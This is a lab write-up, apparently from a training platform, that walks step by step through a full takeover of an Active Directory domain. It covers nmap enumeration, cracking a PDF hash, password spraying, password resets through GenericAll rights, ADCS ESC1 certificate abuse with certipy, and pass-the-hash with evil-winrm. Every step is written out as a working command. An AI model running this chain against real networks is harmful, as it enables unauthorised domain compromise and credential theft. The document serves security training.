Welcome (AD) easy HSM



```bash
nmap -sC -sV -A 10.1.162.36 -T4
```

```bash
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 04:37 -0500
Nmap scan report for 10.1.162.36
Host is up (0.28s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-16 09:38:05Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Not valid before: 2026-12-06T19:15:23
|_Not valid after:  2027-06-07T19:15:23
| rdp-ntlm-info: 
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-16T09:39:01+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time: 
|   date: 2026-12-16T09:39:02
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   278.66 ms 10.200.0.1
2   ...
3   280.55 ms 10.1.162.36

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 101.12 seconds
```

Generating the host files for the targeted IP to add to etc/hosts 

```bash
nxc smb 10.1.162.36 -u 'e.hills' -p 'Il0vemyj0b2025!' --generate-hosts-file hosts.txt
```

Smb shares to observe the access permission of my current credentials 

```bash
nxc smb WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --shares 
```

<img width="1287" height="281" alt="image" src="https://github.com/user-attachments/assets/942b3d56-c701-4aa2-bc09-4193d757f717" />


Checking the Users in the AD from the e.hills username 

```bash
nxc ldap WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users 
```

<img width="1708" height="332" alt="image" src="https://github.com/user-attachments/assets/3d0bfe82-42ec-4eed-9288-6ca57fbc5aca" />


getting users to a text file 

```bash
nxc ldap WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users-export output.txt
```

<img width="1694" height="356" alt="image" src="https://github.com/user-attachments/assets/1419f815-63a9-4ca2-8648-9b7e1a66f112" />


Since we have Read permission for HR for our credentials "e.hills" "Il0vemyj0b2025!" establishing a smb client connection to e.hills HR.

```bash
smbclient //10.1.162.36/"Human Resources" -U e.hills%'Il0vemyj0b2025!'
```

<img width="1179" height="274" alt="image" src="https://github.com/user-attachments/assets/c2219b20-ea59-4d49-a553-4f993f5ad273" />


There are some PDF file form the HR so downloading all the files in HR for review 

<img width="776" height="407" alt="image" src="https://github.com/user-attachments/assets/5a2f23a7-3aa6-46bf-b9d9-cfeff7b7bf87" />

get all using mget *

<img width="1557" height="146" alt="image" src="https://github.com/user-attachments/assets/63a88005-c39b-41bc-b324-1ab4b66cb71f" />

downloaded files 

<img width="1072" height="292" alt="image" src="https://github.com/user-attachments/assets/2905f0f3-aa9e-40f8-9f42-0b788a4bdc8f" />

There are five files in the HR folder but 4 are accessible and the 5th file is locked so Cracking the hash with john to access the pdf since i didn't find anything useful from other PDF files.

<img width="1072" height="292" alt="image" src="https://github.com/user-attachments/assets/d3b6d093-7d7b-4cb5-9137-0619ac5e7cb4" />

we got the password by cracking it using john 

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
```

Inside the pdf there is default password for users so i tried password spraying against all users 

<img width="1190" height="793" alt="image" src="https://github.com/user-attachments/assets/30cbc5f3-73a0-47ee-844e-637e49604e3b" />

password sprayed against all users and found a.harris password so checking the shares of the user 

```bash
nxc smb WELCOME.local -u 'a.harris' -p 'Welcome2025!@' --shares
```

<img width="1851" height="254" alt="image" src="https://github.com/user-attachments/assets/ee0d833c-5a15-46cc-8546-30609fd86868" />


Evil-winrm access for the harris

<img width="1355" height="245" alt="image" src="https://github.com/user-attachments/assets/ac420ed6-9dd9-4a32-96e2-37649e1787c0" />

getting the user.txt 

<img width="1060" height="687" alt="image" src="https://github.com/user-attachments/assets/18a7e383-5816-4b64-8218-b34d81f19b6d" />

we got the user.txt and cat and the flag 

listing all the privileges of a.harris

```bash
whoami /priv
```

<img width="753" height="227" alt="image" src="https://github.com/user-attachments/assets/d9e5328f-8b49-4b11-9628-ab8ae838b90f" />


Blood-Hound loot collection of the target ( i use bloodhound-python u can use nxc or Bloodyad or rust hound depends on ur choice )

```bash
bloodhound-python -d WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' -ns 10.1.162.36 -c All --zip 
```

<img width="1456" height="399" alt="image" src="https://github.com/user-attachments/assets/0796bc9c-9e68-473f-8286-f677f6151399" />

Domain admins on bloodhound 

<img width="802" height="313" alt="image" src="https://github.com/user-attachments/assets/036e5090-80aa-46ba-9041-b89986af7ef2" />


Also the out current user doesn't show any outbound object controls

<img width="1046" height="247" alt="image" src="https://github.com/user-attachments/assets/83fe1fa2-6a10-45b8-b165-f5e96e88286b" />

Since we have full access to A.HARRIS we can use his account to change the password of I.PARK cuz we have generic all access. i used Bloodyad to change the password 


<img width="734" height="189" alt="image" src="https://github.com/user-attachments/assets/fd64ce23-ce60-4d97-89dd-945bebbe7ad9" />


changing the password of park using Bloodyad

```bash
bloodyad -u 'a.harris' -p 'Welcome2025!@' -d WELCOME.local -i 10.1.162.36 set password 'I.PARK@WELCOME.LOCAL' 'pwned123!'
[+] Password changed successfully!
```

shares of the user 

<img width="1462" height="294" alt="image" src="https://github.com/user-attachments/assets/31ade27e-c641-4af2-96fd-95a0083c2680" />

Out-Bound shares of I.PARK

<img width="1027" height="456" alt="image" src="https://github.com/user-attachments/assets/c8c0970e-3c31-4d24-a96e-785e19041531" />


Changing the password of SVC_CA using I.PARK and Bloodyad 

```bash
bloodyad -u 'I.PARK' -p 'pwned123!' -d WELCOME.local -i 10.1.162.36 set password 'SVC_CA@WELCOME.LOCAL' 'pwned123!'
```

<img width="1288" height="132" alt="image" src="https://github.com/user-attachments/assets/11de51ca-c112-4e6c-8b4b-e583780c4b99" />


checking shares to check the permissions that i have on the users

```bash
nxc smb WELCOME.local -u 'SVC_CA' -p 'pwned123!' --shares
```

<img width="1292" height="271" alt="image" src="https://github.com/user-attachments/assets/f3e7a1e7-e7c7-4c78-97c7-04c7126d5943" />


Checking for RDP access using netexec 

<img width="1290" height="106" alt="image" src="https://github.com/user-attachments/assets/114caae0-3a86-45e6-974e-84a0ccb958e2" />


checking for ADCS

```bash
xypher@kali:~/Desktop/hacksmarter/welcome/lab$ nxc ldap "WELCOME.local" -u 'SVC_CA' -p 'pwned123!' -M certipy-find
```

```bash
xypher@kali:~/Desktop/hacksmarter/welcome/lab$ nxc ldap "WELCOME.local" -u 'SVC_CA' -p 'pwned123!' -M certipy-find
LDAP          10.1.162.36     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never) 
LDAP          10.1.162.36     389    DC01             [+] WELCOME.local\SVC_CA:pwned123! 
CERTIPY-...   10.1.162.36     389    DC01             Certificate Authorities
CERTIPY-...   10.1.162.36     389    DC01               0
CERTIPY-...   10.1.162.36     389    DC01                 CA Name                             : WELCOME-CA
CERTIPY-...   10.1.162.36     389    DC01                 DNS Name                            : DC01.WELCOME.local
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Validity Start          : 2025-09-13 16:39:33+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Validity End            : 2030-09-13 16:49:33+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Web Enrollment
CERTIPY-...   10.1.162.36     389    DC01                   HTTP
CERTIPY-...   10.1.162.36     389    DC01                     Enabled                         : False
CERTIPY-...   10.1.162.36     389    DC01                   HTTPS
CERTIPY-...   10.1.162.36     389    DC01                     Enabled                         : False
CERTIPY-...   10.1.162.36     389    DC01                 User Specified SAN                  : Disabled
CERTIPY-...   10.1.162.36     389    DC01                 Request Disposition                 : Issue
CERTIPY-...   10.1.162.36     389    DC01                 Enforce Encryption for Requests     : Enabled
CERTIPY-...   10.1.162.36     389    DC01                 Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
CERTIPY-...   10.1.162.36     389    DC01                 Permissions
CERTIPY-...   10.1.162.36     389    DC01                   Owner                             : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                   Access Rights
CERTIPY-...   10.1.162.36     389    DC01                     ManageCa                        : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     ManageCertificates              : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Enroll                          : WELCOME.LOCAL\Authenticated Users
CERTIPY-...   10.1.162.36     389    DC01             Certificate Templates
CERTIPY-...   10.1.162.36     389    DC01               0
CERTIPY-...   10.1.162.36     389    DC01                 Template Name                       : Welcome-Template
CERTIPY-...   10.1.162.36     389    DC01                 Display Name                        : Welcome-Template
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Authorities             : WELCOME-CA
CERTIPY-...   10.1.162.36     389    DC01                 Enabled                             : True
CERTIPY-...   10.1.162.36     389    DC01                 Client Authentication               : True
CERTIPY-...   10.1.162.36     389    DC01                 Enrollment Agent                    : False
CERTIPY-...   10.1.162.36     389    DC01                 Any Purpose                         : False
CERTIPY-...   10.1.162.36     389    DC01                 Enrollee Supplies Subject           : True
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Name Flag               : EnrolleeSuppliesSubject
CERTIPY-...   10.1.162.36     389    DC01                 Enrollment Flag                     : PublishToDs
CERTIPY-...   10.1.162.36     389    DC01                 Extended Key Usage                  : Server Authentication
CERTIPY-...   10.1.162.36     389    DC01                                                       Client Authentication
CERTIPY-...   10.1.162.36     389    DC01                 Requires Manager Approval           : False
CERTIPY-...   10.1.162.36     389    DC01                 Requires Key Archival               : False
CERTIPY-...   10.1.162.36     389    DC01                 Authorized Signatures Required      : 0
CERTIPY-...   10.1.162.36     389    DC01                 Schema Version                      : 2
CERTIPY-...   10.1.162.36     389    DC01                 Validity Period                     : 1 year
CERTIPY-...   10.1.162.36     389    DC01                 Renewal Period                      : 6 weeks
CERTIPY-...   10.1.162.36     389    DC01                 Minimum RSA Key Length              : 2048
CERTIPY-...   10.1.162.36     389    DC01                 Template Created                    : 2025-09-14T03:12:52+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Template Last Modified              : 2025-10-30T02:19:35+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Permissions
CERTIPY-...   10.1.162.36     389    DC01                   Enrollment Permissions
CERTIPY-...   10.1.162.36     389    DC01                     Enrollment Rights               : WELCOME.LOCAL\svc ca
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                   Object Control Permissions
CERTIPY-...   10.1.162.36     389    DC01                     Owner                           : WELCOME.LOCAL\Administrator
CERTIPY-...   10.1.162.36     389    DC01                     Full Control Principals         : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Owner Principals          : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Property Enroll           : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                 [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
CERTIPY-...   10.1.162.36     389    DC01                 [!] Vulnerabilities
CERTIPY-...   10.1.162.36     389    DC01                   ESC1                              : Enrollee supplies subject and template allows client authentication.
CERTIPY-...   10.1.162.36     389    DC01                   ESC17                             : Enrollee supplies subject and template allows server authentication.
CERTIPY-...   10.1.162.36     389    DC01                 [*] Remarks
CERTIPY-...   10.1.162.36     389    DC01                   ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details
```

exploiting the ESC1 

```bash 
certipy-ad req -u 'SVC_CA@WELCOME.LOCAL' -p 'pwned123!' -dc-ip 10.1.162.36 -target 10.1.162.36 -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@welcome.local' -sid 'S-1-5-21-141921413-1529318470-1830575104-1112'
```

<img width="1480" height="237" alt="image" src="https://github.com/user-attachments/assets/2d7140d5-16d3-46c0-b473-0f842c4e273b" />


authenticating the cert  

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.162.36 
```

<img width="1170" height="278" alt="image" src="https://github.com/user-attachments/assets/d0025551-2e23-4612-b09e-be3c19cba516" />


first is LM hash 
so make sure to pass the second hash called NTLM hash to access 

passing the hash using evil-winRM

```bash 
evil-winrm -u 'SVC_CA' -H '0cf1b799460a39c852068b7c0574677a' -i WELCOME.local
```

also we can use nxc

```bash
nxc winrm dc01.welcome.local -u administrator -H put-your-hash-here
```

<img width="1350" height="169" alt="image" src="https://github.com/user-attachments/assets/51683a4b-0c8f-40b5-9339-232f681810be" />


## **FULLY Compromised the admin** 

<img width="863" height="671" alt="image" src="https://github.com/user-attachments/assets/98ecb5c9-898b-41e5-b3f4-e09c25b9b041" />


## Compromised the full domain 


